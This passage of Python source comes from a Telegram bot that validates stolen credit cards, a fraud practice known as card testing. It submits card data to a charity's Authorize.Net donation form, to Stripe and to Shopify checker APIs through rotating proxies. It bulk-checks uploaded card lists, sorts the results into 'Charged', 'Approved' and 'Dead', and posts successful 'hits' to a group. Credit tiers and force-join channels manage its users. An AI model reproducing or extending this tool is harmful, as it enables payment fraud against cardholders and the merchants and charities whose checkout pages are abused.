                "give_first": fname,
                "give_last": lname,
                "give_email": email,
                "give_authorize_data_descriptor": descriptor,
                "give_authorize_data_value": value,
                "give_action": "purchase",
                "give-gateway": "authorize",
                "give-form-hash": form_hash,
                "card_address": "123 Main St",
                "card_city": "New York",
                "card_state": "NY",
                "card_zip": "10001",
                "billing_country": "US",
                "card_number": "0000000000000000",
                "card_cvc": "000",
                "card_name": "0000000000000000",
                "card_exp_month": "00",
                "card_exp_year": "00",
                "card_expiry": "00 / 00",
            }
            async with await _proxy_aware_post(
                sess,
                f"{_AU_BASE_URL}/donate/?payment-mode=authorize&form-id={_AU_FORM_ID}",
                px_u,
                data=post_data,
                headers={"User-Agent": ua, "Origin": _AU_BASE_URL, "Referer": f"{_AU_BASE_URL}/donate/?form-id={_AU_FORM_ID}"},
                ssl=False,
            ) as r_sub:
                res_html = await r_sub.text(errors="ignore")

            low = res_html.lower()
            if "donation confirmation" in low or "thank you" in low or "payment complete" in low:
                return {"status": "Charged", "message": "CHARGED $1.00 (Authorize.Net)", "card": cc_full, "gateway": "AUTHORIZE.NET $1.00", "price": "1.00 USD"}
            err_match = re.search(r'class="give_error">(.*?)<', res_html, re.DOTALL)
            if err_match:
                clean_e = re.sub(r"<[^>]+>", "", err_match.group(1)).strip()
                if any(k in clean_e.lower() for k in ("cvv", "cvc", "avs", "address", "zip", "insufficient")):
                    return {"status": "Approved", "message": clean_e[:150], "card": cc_full, "gateway": "AUTHORIZE.NET $1.00", "price": "1.00 USD"}
                return {"status": "Dead", "message": clean_e[:150], "card": cc_full, "gateway": "AUTHORIZE.NET $1.00", "price": "1.00 USD"}
            return {"status": "Dead", "message": "Transaction Declined", "card": cc_full, "gateway": "AUTHORIZE.NET $1.00", "price": "1.00 USD"}
    except Exception as e:
        return {"status": "Dead", "message": f"Error: {str(e)[:100]}", "card": cc_full, "gateway": "AUTHORIZE.NET $1.00", "price": "1.00 USD"}


async def check_stripe_auth_card(cc_full: str, proxy_str: str | None = None) -> dict:
    api_base = pick_stripe_api()
    sep = "&" if "?" in api_base else "?"
    target_url = f"{api_base}{sep}cc={quote((cc_full or '').strip(), safe='|:')}"
    timeout = aiohttp.ClientTimeout(total=45, connect=12)
    try:
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(target_url, ssl=False) as resp:
                http_code = resp.status
                raw_text = await resp.text(errors="ignore")
        try:
            data = json.loads(raw_text)
        except Exception:
            data = None

        if not isinstance(data, dict):
            snippet = re.sub(r"\s+", " ", (raw_text or "")).strip()[:120]
            detail = f"HTTP {http_code}: {snippet}" if snippet else f"HTTP {http_code} non-JSON"
            return {"status": "Site Error", "message": detail[:180], "card": cc_full, "gateway": "STRIPE AUTH", "price": "1.00 USD"}

        st_raw = str(data.get("status") or "Dead").strip()
        msg_raw = str(data.get("response") or data.get("message") or data.get("error") or st_raw).strip()
        price_raw = str(data.get("price") or "1").strip()
        curr_raw = str(data.get("currency") or "USD").strip().upper()
        st_low = st_raw.lower()

        if st_low in ("charged", "live", "approved"):
            norm_st = "Charged" if st_low == "charged" else "Approved"
        elif st_low in ("declined", "dead"):
            norm_st = "Dead"
        elif any(k in msg_raw.lower() for k in ("connectionpool", "timed out", "timeout", "givewp connection", "502", "503", "504")):
            norm_st = "Site Error"
        else:
            norm_st = "Site Error"

        if not msg_raw or msg_raw.lower() in ("error", "stripe api error"):
            msg_raw = f"API HTTP {http_code} error"

        return {
            "status": norm_st,
            "message": msg_raw[:180],
            "card": str(data.get("card") or cc_full),
            "gateway": "STRIPE AUTH",
            "price": f"{price_raw} {curr_raw}",
        }
    except asyncio.TimeoutError:
        return {"status": "Site Error", "message": "Stripe API timeout (45s)", "card": cc_full, "gateway": "STRIPE AUTH", "price": "1.00 USD"}
    except aiohttp.ClientError as exc:
        err_detail = str(exc).strip() or type(exc).__name__
        return {"status": "Site Error", "message": f"ConnErr: {err_detail[:130]}", "card": cc_full, "gateway": "STRIPE AUTH", "price": "1.00 USD"}
    except Exception as exc:
        err_detail = str(exc).strip() or type(exc).__name__
        return {"status": "Site Error", "message": f"{type(exc).__name__}: {err_detail[:120]}", "card": cc_full, "gateway": "STRIPE AUTH", "price": "1.00 USD"}


# ============================================================
# HANDLERS
# ============================================================
PRICE_FILTERS_FILE = "price_filters.json"
DEFAULT_PRICE_FILTERS = [
    {"name": "0~10", "min": 0.0, "max": 10.0},
    {"name": "10~50", "min": 10.0, "max": 50.0},
    {"name": "50~200", "min": 50.0, "max": 200.0},
    {"name": "200+", "min": 200.0, "max": 999999.0},
    {"name": "All Sites", "min": 0.0, "max": 999999.0, "all": True},
]
COLLECT_DATA: dict[int, dict] = {}
_PENDING_FEEDBACKS: dict[str, dict] = {}
_FB_EXCLUDED_CHAT_ID = None
_UPCOMING_GATE_NAMES = {"pp", "mpp", "au", "mau"}


def _get_all_broadcast_chats() -> list:
    targets = []
    seen = set()
    for item in (sync_channel_runtime() or []):
        cid = item.get("id") if isinstance(item, dict) else item
        if cid is None:
            continue
        key = str(cid).strip()
        if key and key not in seen:
            seen.add(key)
            targets.append(cid)
    extra_key = "-1005903290297"
    if extra_key not in seen:
        seen.add(extra_key)
        targets.append(-1005903290297)
    return targets


MAX_FREE_FILE_LINES = 500


def _has_active_check_session(user_id: int) -> bool:
    if USER_ACTIVE_BULK.get(user_id):
        return True
    return any(
        (sess.get("owner_id") == user_id) and (not sess.get("stopped")) and (sess.get("paused") != "stopping")
        for sess in active_sessions.values()
    )


async def _enforce_concurrent_and_free_line_cap(event, user_id: int, raw_content: str, card_count: int) -> bool:
    if is_admin(user_id):
        return True
    if _has_active_check_session(user_id):
        await event.reply(
            premium_emoji("⚠️ <b>Aapki checking pehle se chal rahi hai!</b> Ek saath ek se zyada files check nahi kar sakte."),
            parse_mode="html"
        )
        return False
    if not is_premium(user_id):
        total_lines = len((raw_content or "").splitlines())
        if total_lines > MAX_FREE_FILE_LINES or card_count > MAX_FREE_FILE_LINES:
            await event.reply(
                premium_emoji(
                    f"❌ <b>Free User Limit:</b> Ek baar mein sirf <b>{MAX_FREE_FILE_LINES} lines/cards</b> tak ki file check kar sakte hain."
                ),
                parse_mode="html"
            )
            return False
    return True


async def enforce_user_check_limits(event, user_id: int, card_count: int = 1, is_bulk: bool = False) -> tuple[bool, dict]:
    limits = get_user_tier_limits(user_id)
    if is_admin(user_id):
        return True, limits

    now = time.monotonic()
    if is_bulk:
        if USER_ACTIVE_BULK.get(user_id):
            await event.reply(
                premium_emoji("⚠️ <b>Aapka ek bulk check already chal raha hai!</b> Pehle usse complete ya <code>/stop</code> hone dein."),
                parse_mode="html"
            )
            return False, limits
        last_b = USER_LAST_BULK_TS.get(user_id, 0.0)
        wait_b = limits["bulk_cd"] - (now - last_b)
        if wait_b > 0:
            await event.reply(
                premium_emoji(f"⏳ <b>Cooldown:</b> Agla bulk check chalane ke liye <code>{int(wait_b)+1}s</code> wait karo."),
                parse_mode="html"
            )
            return False, limits
    else:
        last_s = USER_LAST_SINGLE_TS.get(user_id, 0.0)
        wait_s = limits["single_cd"] - (now - last_s)
        if wait_s > 0:
            await event.reply(
                premium_emoji(f"⏳ <b>Cooldown:</b> <code>{wait_s:.1f}s</code> wait karo."),
                parse_mode="html"
            )
            return False, limits

    usage = get_daily_usage(user_id)
    avail_credits = get_user_credits(user_id)
    if usage["cc_count"] + card_count > limits["daily_cap"] and avail_credits < card_count:
        await event.reply(
            premium_emoji(
                f"❌ <b>Daily Limit Reached ({limits['daily_cap']} CC) & Insufficient Credits!</b>\n"
                f"🎁 Har 8 ghante mein <code>/claim</code> karke <b>1,500 credits</b> lo ya Premium upgrade karo."
            ),
            parse_mode="html"
        )
        return False, limits

    if avail_credits >= card_count:
        deduct_user_credits(user_id, card_count)
    elif usage["cc_count"] + card_count > limits["daily_cap"]:
        await event.reply(
            premium_emoji(f"❌ <b>Credits kam hain!</b> Needed: <code>{card_count}</code> | Available: <code>{avail_credits}</code>\nUse <code>/claim</code>"),
            parse_mode="html"
        )
        return False, limits

    if is_bulk:
        USER_LAST_BULK_TS[user_id] = now
    else:
        USER_LAST_SINGLE_TS[user_id] = now
    return True, limits


@bot.on(events.NewMessage(pattern=r"^/claim(?:@\w+)?$"))
async def claim_credits_cmd(event):
    user_id = event.sender_id
    save_user(user_id)
    if not await gate_user_access(event, require_full_check=True):
        return

    if is_admin(user_id):
        await event.reply(
            premium_emoji("👑 <b>Owner/Admin ke liye credits already Unlimited (∞) hain!</b>"),
            parse_mode="html"
        )
        return

    db = _load_credits_db()
    key = str(user_id)
    rec = db.get(key, {"credits": 0, "last_claim": 0.0})
    now = time.time()
    last_claim = float(rec.get("last_claim", 0.0))
    elapsed = now - last_claim

    if elapsed < CLAIM_COOLDOWN_SEC:
        rem = int(CLAIM_COOLDOWN_SEC - elapsed)
        hrs = rem // 3600
        mins = (rem % 3600) // 60
        secs = rem % 60
        await event.reply(
            premium_emoji(
                f"⏳ <b>Claim Cooldown Active!</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"💳 <b>Current Credits:</b> <code>{int(rec.get('credits', 0))}</code>\n"
                f"🕒 <b>Next Claim In:</b> <code>{hrs}h {mins}m {secs}s</code>"
            ),
            parse_mode="html"
        )
        return

    new_bal = int(rec.get("credits", 0)) + CLAIM_REWARD_CREDITS
    rec["credits"] = new_bal
    rec["last_claim"] = now
    db[key] = rec
    _save_credits_db(db)

    await event.reply(
        premium_emoji(
            f"🎁 <b>CREDITS CLAIMED SUCCESSFULLY!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"➕ <b>Claimed:</b> <code>+{CLAIM_REWARD_CREDITS} Credits</code>\n"
            f"💰 <b>Total Balance:</b> <code>{new_bal} Credits</code>\n"
            f"⏰ <b>Next Claim:</b> <code>After 8 Hours</code>"
        ),
        parse_mode="html"
    )


@bot.on(events.NewMessage(pattern=r"^/(?:credits|bal|balance)(?:@\w+)?$"))
async def check_credits_cmd(event):
    user_id = event.sender_id
    save_user(user_id)
    if not await gate_user_access(event, require_full_check=False):
        return
    bal = "∞ (Unlimited)" if is_admin(user_id) else f"{get_user_credits(user_id)} Credits"
    lim = get_user_tier_limits(user_id)
    await event.reply(
        premium_emoji(
            f"💳 <b>YOUR CREDITS & LIMITS</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"💠 <b>Tier:</b> <code>{lim['tier']}</code>\n"
            f"💰 <b>Balance:</b> <code>{bal}</code>\n"
            f"📦 <b>Max File Size:</b> <code>{lim['file_cap']} CC</code> | <b>Workers:</b> <code>{lim['workers']}</code>\n"
            f"🎁 <b>Free Claim:</b> <code>/claim</code> (<code>+1500</code> every 8h)"
        ),
        parse_mode="html"
    )


@bot.on(events.CallbackQuery(pattern=b"verify_force_join"))
async def verify_force_join_handler(event):
    user_id = event.sender_id
    ok, missing = await check_force_join(user_id)
    if ok:
        save_verified(user_id)
        await event.answer("✅ Sabhi channels & groups verified!", alert=True)
        await event.edit(
            premium_emoji("✅ <b>Force Join Verified!</b>\n\nAb <code>/start</code> bhejo."),
            parse_mode="html"
        )
    else:
        names = ", ".join([m["label"] for m in missing])
        await event.answer(f"❌ Abhi baaki hai: {names}", alert=True)


async def _verify_bot_admin_and_export_link(bot_client, chat_id: int, provided_url: str = "") -> tuple[bool, str, str]:
    try:
        entity = await bot_client.get_entity(int(chat_id))
    except Exception as e:
        return False, f"Entity resolve failed: {str(e)[:90]}", ""

    try:
        me = await bot_client.get_me()
        part = await bot_client(GetParticipantRequest(channel=entity, participant=me.id))
        p_obj = getattr(part, "participant", None)
        p_type = type(p_obj).__name__
        is_admin_or_creator = p_type in (
            "ChannelParticipantAdmin",
            "ChannelParticipantCreator",
            "ChatParticipantAdmin",
            "ChatParticipantCreator",
        )
        if not is_admin_or_creator:
            perms = await bot_client.get_permissions(entity, me.id)
            is_admin_or_creator = bool(getattr(perms, "is_admin", False) or getattr(perms, "is_creator", False))
        if not is_admin_or_creator:
            return False, "Bot is not an admin in this channel/group.", ""
    except Exception as e:
        return False, f"Admin verification failed (make bot admin first): {str(e)[:90]}", ""

    invite_url = (provided_url or "").strip()
    if not invite_url:
        uname = getattr(entity, "username", None)
        if uname:
            invite_url = f"https://t.me/{uname}"
        else:
            try:
                inv = await bot_client(ExportChatInviteRequest(peer=entity))
                invite_url = getattr(inv, "link", "") or ""
            except Exception:
                invite_url = ""

    if not invite_url:
        invite_url = MAIN_CHANNEL_URL

    title = getattr(entity, "title", None) or str(chat_id)
    return True, title, invite_url


def _parse_addtarget_args(raw_text: str) -> tuple[int | None, str, str]:
    tokens = [t.strip() for t in (raw_text or "").split() if t.strip()]
    chat_id = None
    url = ""
    label_parts = []
    for tok in tokens:
        if chat_id is None and tok.lstrip("-").isdigit():
            val = int(tok)
            if val < 0:
                chat_id = val
                continue
        if not url and (tok.startswith("https://t.me/") or tok.startswith("http://t.me/") or tok.startswith("t.me/")):
            url = tok if tok.startswith("http") else f"https://{tok}"
            continue
        label_parts.append(tok)
    label = " ".join(label_parts).strip()
    return chat_id, url, label


@bot.on(events.NewMessage(pattern=r"^/(?:addchannel|addgroup|addforce)(?:@\w+)?(?:\s+([\s\S]+))?$"))
async def add_force_join_target_cmd(event):
    if not is_admin(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Admin / Owner only.</b>"), parse_mode="html")
        return

    m = event.pattern_match
    chat_id, url, label = _parse_addtarget_args(m.group(1) if m else "")
    if chat_id is None:
        await event.reply(
            premium_emoji(
                "❌ <b>Usage:</b> <code>/addchannel -100xxxxxxxxxx [https://t.me/...] [Label]</code>\n"
                "<i>Bot ko us channel/group mein admin banana zaroori hai.</i>"
            ),
            parse_mode="html"
        )
        return

    status_msg = await event.reply(premium_emoji(f"🔄 Checking bot admin rights in <code>{chat_id}</code>..."), parse_mode="html")
    ok, info_or_title, resolved_url = await _verify_bot_admin_and_export_link(bot, chat_id, url)
    if not ok:
        await status_msg.edit(premium_emoji(f"❌ <b>Failed:</b> <code>{info_or_title}</code>"), parse_mode="html")
        return

    cfg = load_channels_config()
    main_id = int(cfg["main_channel"]["id"])
    final_label = label or f"[🜏] {info_or_title[:28]}"

    if chat_id == main_id:
        cfg["main_channel"]["url"] = resolved_url
        cfg["main_channel"]["label"] = label or cfg["main_channel"]["label"]
    else:
        extras = [x for x in cfg["extra_targets"] if int(x["id"]) != chat_id]
        extras.append({"id": chat_id, "label": final_label, "url": resolved_url})
        cfg["extra_targets"] = extras

    save_channels_config(cfg)
    targets = sync_channel_runtime()

    await status_msg.edit(
        premium_emoji(
            f"✅ <b>Added to Force-Join Targets!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>📌 ID:</b> <code>{chat_id}</code>\n"
            f"<b>🏷️ Label:</b> <code>{final_label}</code>\n"
            f"<b>🔗 Link:</b> <code>{resolved_url}</code>\n"
            f"<b>📊 Active Force-Join Count:</b> <code>{len(targets)}</code>"
        ),
        parse_mode="html"
    )


@bot.on(events.NewMessage(pattern=r"^/(?:rmchannel|rmgroup|rmforce)\s+(-?\d+)$"))
async def remove_force_join_target_cmd(event):
    if not is_admin(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Admin / Owner only.</b>"), parse_mode="html")
        return

    m = event.pattern_match
    if not m:
        return
    target_id = int(m.group(1))
    cfg = load_channels_config()
    if target_id == int(cfg["main_channel"]["id"]):
        await event.reply(premium_emoji("⚠️ <b>Main channel remove nahi kiya ja sakta.</b>"), parse_mode="html")
        return

    before = len(cfg["extra_targets"])
    cfg["extra_targets"] = [x for x in cfg["extra_targets"] if int(x["id"]) != target_id]
    if len(cfg["extra_targets"]) == before:
        await event.reply(premium_emoji(f"❌ Target <code>{target_id}</code> list mein nahi mila."), parse_mode="html")
        return

    save_channels_config(cfg)
    targets = sync_channel_runtime()
    await event.reply(
        premium_emoji(f"🗑 <b>Removed <code>{target_id}</code></b> | Active Force-Join: <code>{len(targets)}</code>"),
        parse_mode="html"
    )


@bot.on(events.NewMessage(pattern=r"^/(?:channels|forcechannels)(?:@\w+)?$"))
async def list_force_join_targets_cmd(event):
    if not is_admin(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Admin / Owner only.</b>"), parse_mode="html")
        return

    targets = sync_channel_runtime()
    lines = [f"• <code>{t['id']}</code> — <b>{t['label']}</b> ({t['url']})" for t in targets]
    await event.reply(
        premium_emoji(
            f"📢 <b>FORCE-JOIN CHANNELS / GROUPS ({len(targets)})</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n" + "\n".join(lines)
        ),
        parse_mode="html"
    )


@bot.on(events.NewMessage(pattern=r"^/cc(?:@\w+)?(?:\s|$)"))
async def single_cc_check(event):
    user_id = event.sender_id
    save_user(user_id)

    if not await gate_user_access(event, require_full_check=True):
        return

    ok_lim, _ = await enforce_user_check_limits(event, user_id, card_count=1, is_bulk=False)
    if not ok_lim:
        return

    text = event.message.text or ""
    parts = text.split(" ", 1)
    if len(parts) < 2 or not parts[1].strip():
        await event.reply("Usage: `/cc 5209430225796165|01|2027|458`")
        return

    try:
        sender = await event.get_sender()
        first_name = sender.first_name if sender and sender.first_name else "User"
    except Exception:
        first_name = "User"

    user_sites = get_user_sites_sync(user_id)
    global_sites = load_sites()

    if user_sites:
        sites = user_sites
        site_source = "YOUR SITES"
    elif global_sites:
        sites = global_sites
        site_source = "BOT SITES"
    else:
        await event.reply(premium_emoji(
            "❌ <b>No sites available!</b>\n\n"
            "📌 <b>Add your sites first:</b>\n"
            "<code>/addsites https://yoursite.com</code>\n\n"
            "💡 <b>Or check bot sites:</b>\n"
            "<code>/site</code>"
        ), parse_mode="html")
        return

    proxies = load_proxies()
    if not proxies:
        ok_px, _, _ = await fetch_and_save_proxyscrape_proxies()
        proxies = load_proxies() if ok_px else []
    if not proxies:
        await notify_owner_alert("NO PROXIES", "/cc check ke waqt koi proxy nahi mili.")
        await event.reply(premium_emoji("❌ No proxies available."), parse_mode="html")
        return

    cards = extract_cc(parts[1].strip())
    if not cards:
        await event.reply(premium_emoji("❌ Invalid CC format. Use: card|mm|yyyy|cvv"), parse_mode="html")
        return

    card = cards[0]
    status_msg = await event.reply(premium_emoji(f"<b>⚡ Checking with {site_source}...</b>"), parse_mode="html")

    try:
        _t_single = time.monotonic()
        result = await check_card_with_retry(card, sites, proxies, max_retries=12)
        _elapsed_single = time.monotonic() - _t_single
        update_daily_usage(user_id, 1)

        final_resp = await _format_hit_card(
            user_id, result, result.get("status", "Declined"), first_name,
            elapsed_sec=_elapsed_single, mask_card=False
        )
        cc_copy = result["card"]
        buttons = [[Button.inline("𝘾𝙊𝙋𝙔 𝘾𝘾", f"copycc_{cc_copy}".encode())]]

        try:
            await status_msg.delete()
        except Exception:
            pass

        await send_to_chat(event.chat_id, premium_emoji(final_resp), buttons=buttons, parse_mode="html")

        if result["status"] in ["Charged", "Approved"]:
            await send_realtime_hit_group(user_id, result, result["status"], first_name, elapsed_sec=_elapsed_single)
            if event.chat_id != user_id and not _is_strict_owner(user_id):
                await send_realtime_hit_dm(user_id, result, result["status"], first_name, elapsed_sec=_elapsed_single)
            elif not _is_strict_owner(user_id):
                await send_to_chat(user_id, premium_emoji(f"<code>{FB_PROMPT_TEXT}</code>"), parse_mode="html")

    except Exception as e:
        try:
            await status_msg.edit(premium_emoji(f"❌ Error: {str(e)[:80]}"), parse_mode="html")
        except Exception:
            await event.reply(premium_emoji(f"❌ Error: {str(e)[:80]}"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/chk(?:@\w+)?(?:\s|$)"))
async def shopify_bulk_check(event):
    user_id = event.sender_id
    chat_id = event.chat_id
    save_user(user_id)

    if not await gate_user_access(event, require_full_check=True):
        return

    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("📄 Reply to a .txt file with <code>/chk</code>"), parse_mode="html")
        return

    reply_msg = await event.get_reply_message()
    if not reply_msg or not reply_msg.file or not str(reply_msg.file.name).endswith(".txt"):
        await event.reply(premium_emoji("❌ Sirf .txt file reply kar."), parse_mode="html")
        return

    try:
        sender = await event.get_sender()
        username = sender.first_name if sender and sender.first_name else f"user_{user_id}"
    except Exception:
        username = f"user_{user_id}"

    sites = get_checker_sites(user_id)
    proxies = load_proxies()
    if not proxies:
        ok_px, _, _ = await fetch_and_save_proxyscrape_proxies()
        proxies = load_proxies() if ok_px else []
    if not sites or not proxies:
        await event.reply(premium_emoji("❌ Sites ya proxies missing."), parse_mode="html")
        return

    status_msg = await event.reply(premium_emoji("🫆 Processing Shopify file..."), parse_mode="html")
    file_path = await reply_msg.download_media()
    try:
        async with aiofiles.open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            content = await f.read()
    finally:
        try:
            os.remove(file_path)
        except Exception:
            pass

    cards = extract_cc(content)
    if not cards:
        await status_msg.edit(premium_emoji("❌ No valid cards found in file."), parse_mode="html")
        return

    if not await _enforce_concurrent_and_free_line_cap(event, user_id, content, len(cards)):
        try:
            await status_msg.delete()
        except Exception:
            pass
        return

    tier_lim = get_user_tier_limits(user_id)
    if len(cards) > tier_lim["file_cap"]:
        cards = cards[:tier_lim["file_cap"]]
    ok_lim, _ = await enforce_user_check_limits(event, user_id, card_count=len(cards), is_bulk=True)
    if not ok_lim:
        try:
            await status_msg.delete()
        except Exception:
            pass
        return
    USER_ACTIVE_BULK[user_id] = True

    total_cards = len(cards)
    session_key = f"sh_{user_id}_{status_msg.id}"
    all_results = {
        "charged": [], "approved": [], "dead": [], "error_cards": [],
        "errors": 0, "total": total_cards, "checked": 0, "start_time": time.time()
    }
    stop_event = asyncio.Event()
    workers = []
    active_sessions[session_key] = {
        "paused": False, "stopped": False, "stop_event": stop_event, "workers": workers,
        "owner_id": user_id, "chat_id": chat_id, "message_id": status_msg.id,
        "username": username, "results": all_results
    }

    await update_progress(chat_id, status_msg.id, all_results, 0, username, session_key=session_key)

    queue = asyncio.Queue()
    for card in cards:
        await queue.put(card)

    last_ui_update = [time.time()]
    ui_lock = asyncio.Lock()

    connector = aiohttp.TCPConnector(limit=60, ssl=False)
    async with aiohttp.ClientSession(connector=connector) as http_session:
        async def worker():
            while not stop_event.is_set() and session_key in active_sessions:
                state = active_sessions.get(session_key)
                if not state or state.get("stopped") or state.get("paused") == "stopping":
                    break
                if state.get("paused") is True or is_global_paused():
                    try:
                        await asyncio.wait_for(stop_event.wait(), timeout=0.3)
                    except asyncio.TimeoutError:
                        pass
                    continue
                try:
                    card = queue.get_nowait()
                except asyncio.QueueEmpty:
                    break

                try:
                    _t_card = time.monotonic()
                    res = await check_card_with_retry(card, sites, proxies, max_retries=12, session=http_session)
                    _el_card = time.monotonic() - _t_card
                except asyncio.CancelledError:
                    break
                except Exception as e:
                    res = {"status": "Error", "message": str(e)[:100], "card": card, "gateway": "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮", "price": "-", "site": None}

                if stop_event.is_set():
                    break

                all_results["checked"] += 1
                update_daily_usage(user_id, 1)

                if res["status"] == "Charged":
                    all_results["charged"].append(res)
                    if not _is_strict_owner(user_id):
                        await send_realtime_hit_dm(user_id, res, "Charged", username, elapsed_sec=_el_card)
                    await send_realtime_hit_group(user_id, res, "Charged", username, elapsed_sec=_el_card)
                elif res["status"] == "Approved":
                    all_results["approved"].append(res)
                    if not _is_strict_owner(user_id):
                        await send_realtime_hit_dm(user_id, res, "Approved", username, elapsed_sec=_el_card)
                    await send_realtime_hit_group(user_id, res, "Approved", username, elapsed_sec=_el_card)
                elif res["status"] == "Error":
                    all_results["error_cards"].append(res)
                    all_results["errors"] = len(all_results["error_cards"])
                else:
                    all_results["dead"].append(res)

                queue.task_done()
                now = time.time()
                if (now - last_ui_update[0] >= 2.0 or all_results["checked"] == total_cards) and not ui_lock.locked() and not stop_event.is_set():
                    async with ui_lock:
                        last_ui_update[0] = time.time()
                        await update_progress(chat_id, status_msg.id, all_results, all_results["checked"], username, session_key=session_key)

        worker_count = min(tier_lim["workers"], total_cards)
        workers.extend([asyncio.create_task(worker()) for _ in range(worker_count)])

        try:
            await asyncio.gather(*workers, return_exceptions=True)
        finally:
            USER_ACTIVE_BULK.pop(user_id, None)
            active_sessions.pop(session_key, None)
            try:
                await status_msg.delete()
            except Exception:
                pass
            await send_final_results(chat_id, all_results)


def _trigger_session_stop(session_data):
    session_data["stopped"] = True
    session_data["paused"] = "stopping"
    stop_ev = session_data.get("stop_event")
    if stop_ev and not stop_ev.is_set():
        stop_ev.set()
    for w in session_data.get("workers", []):
        if not w.done():
            w.cancel()


@bot.on(events.CallbackQuery(pattern=b"copycc_"))
async def copy_cc_handler(event):
    try:
        cc = event.data.decode("utf-8").split("_", 1)[1]
        await event.answer(f"✅ CC Copied!\n\n{cc}", alert=True)
    except Exception:
        await event.answer("❌ Copy failed", alert=True)


@bot.on(events.CallbackQuery(pattern=b"bucket_"))
async def bucket_download_handler(event):
    try:
        _, kind, session_key = event.data.decode("utf-8").split("_", 2)
    except Exception:
        await event.answer("❌ Invalid request", alert=True)
        return
    session_data = active_sessions.get(session_key)
    if not session_data:
        await event.answer("❌ Session already finished!", alert=True)
        return
    results = session_data.get("results", {})
    if not results.get(kind):
        await event.answer(f"No {kind} cards yet!", alert=True)
        return
    await event.answer(f"📄 Sending {kind} cards...", alert=False)
    await send_filtered_results(event.sender_id, results, kind)


@bot.on(events.CallbackQuery(pattern=b"pause_"))
async def pause_session_handler(event):
    session_key = event.data.decode("utf-8").split("_", 1)[1]
    session_data = active_sessions.get(session_key)
    if not session_data:
        await event.answer("❌ No active session!", alert=True)
        return
    session_data["paused"] = True
    await event.answer("⏸️ Paused!", alert=False)
    results = session_data.get("results", {})
    await update_progress(session_data["chat_id"], event.message_id, results, results.get("checked", 0), session_data.get("username", "User"), session_key=session_key)


@bot.on(events.CallbackQuery(pattern=b"resume_"))
async def resume_session_handler(event):
    session_key = event.data.decode("utf-8").split("_", 1)[1]
    session_data = active_sessions.get(session_key)
    if not session_data:
        await event.answer("❌ No active session!", alert=True)
        return
    session_data["paused"] = False
    await event.answer("▶️ Resumed!", alert=False)
    results = session_data.get("results", {})
    await update_progress(session_data["chat_id"], event.message_id, results, results.get("checked", 0), session_data.get("username", "User"), session_key=session_key)


@bot.on(events.CallbackQuery(pattern=b"stop_"))
async def stop_handler(event):
    session_key = event.data.decode("utf-8").split("_", 1)[1]
    session_data = active_sessions.get(session_key)
    if not session_data:
        await event.answer("⚠️ Session already stopped or finished!", alert=True)
        return
    _trigger_session_stop(session_data)
    await event.answer("🛑 Stopping...", alert=False)
    try:
        await event.edit(buttons=None)
    except Exception:
        pass


@bot.on(events.NewMessage(pattern=r"^/stop(?:@\w+)?$"))
async def stop_command_handler(event):
    user_id = event.sender_id
    user_sessions = [
        (k, v) for k, v in active_sessions.items()
        if v.get("owner_id") == user_id or (is_admin(user_id) and v.get("chat_id") == event.chat_id)
    ]
    if not user_sessions:
        await event.reply(premium_emoji("❌ Koi active mass check session nahi chal raha."), parse_mode="html")
        return
    for _, sess in user_sessions:
        _trigger_session_stop(sess)
    await event.reply(premium_emoji(f"🛑 <b>Stopped {len(user_sessions)} active session(s)!</b>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/stopall(?:@\w+)?$"))
async def stop_all_processes_handler(event):
    if not _is_owner_or_admin(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Admin / Owner only!</b>"), parse_mode="html")
        return
    all_running = list(active_sessions.items())
    MERGE_SESSIONS.clear()
    PENDING_PROXY_FILE_USERS.clear()
    for _, sess in all_running:
        _trigger_session_stop(sess)
    await event.reply(premium_emoji(f"🛑 <b>Stopped {len(all_running)} running session(s).</b>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/pauseall(?:@\w+)?$"))
async def pause_all_processes_handler(event):
    if not _is_owner_or_admin(event.sender_id):
        return
    set_global_paused(True)
    for skey, sess in list(active_sessions.items()):
        if not sess.get("stopped"):
            sess["paused"] = True
    await event.reply(premium_emoji("⏸️ <b>All sessions paused globally.</b>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/resumeall(?:@\w+)?$"))
async def resume_all_processes_handler(event):
    if not _is_owner_or_admin(event.sender_id):
        return
    set_global_paused(False)
    for skey, sess in list(active_sessions.items()):
        if not sess.get("stopped"):
            sess["paused"] = False
    await event.reply(premium_emoji("▶️ <b>All sessions resumed globally.</b>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/addsites?\s+(.+)"))
async def add_shopify_site(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    m = event.pattern_match
    if not m:
        return
    user_id = event.sender_id
    site = m.group(1).strip()
    if not site.startswith("http"):
        site = f"https://{site}"
    status_msg = await event.reply(premium_emoji(f"🔄 Testing Shopify Site...\n\n<code>{site[:60]}</code>"), parse_mode="html")
    proxies = load_proxies()
    if not proxies:
        await status_msg.edit(premium_emoji("❌ No proxies available!"), parse_mode="html")
        return
    proxy = random.choice(proxies)
    test_card = "5154623245618097|03|2032|156"
    api_url = (pick_shopify_api() or SHOPIFY_APIS[0]).rstrip("?")
    url = f"{api_url}?site={site}&cc={test_card}&proxy={proxy}"
    try:
        timeout = aiohttp.ClientTimeout(total=25)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(url) as resp:
                raw = await resp.json(content_type=None)
        if is_dead_site_error(str(raw.get("Response", "")).lower()):
            await status_msg.edit(premium_emoji(f"❌ Site Dead! Not Added.\n\n<code>{site[:60]}</code>"), parse_mode="html")
            return
        if await add_user_site(user_id, site):
            await status_msg.edit(premium_emoji(f"✅ Site Added!\n📊 Total: <code>{len(get_user_sites_sync(user_id))}</code>"), parse_mode="html")
        else:
            await status_msg.edit(premium_emoji("⚠️ Already in your list!"), parse_mode="html")
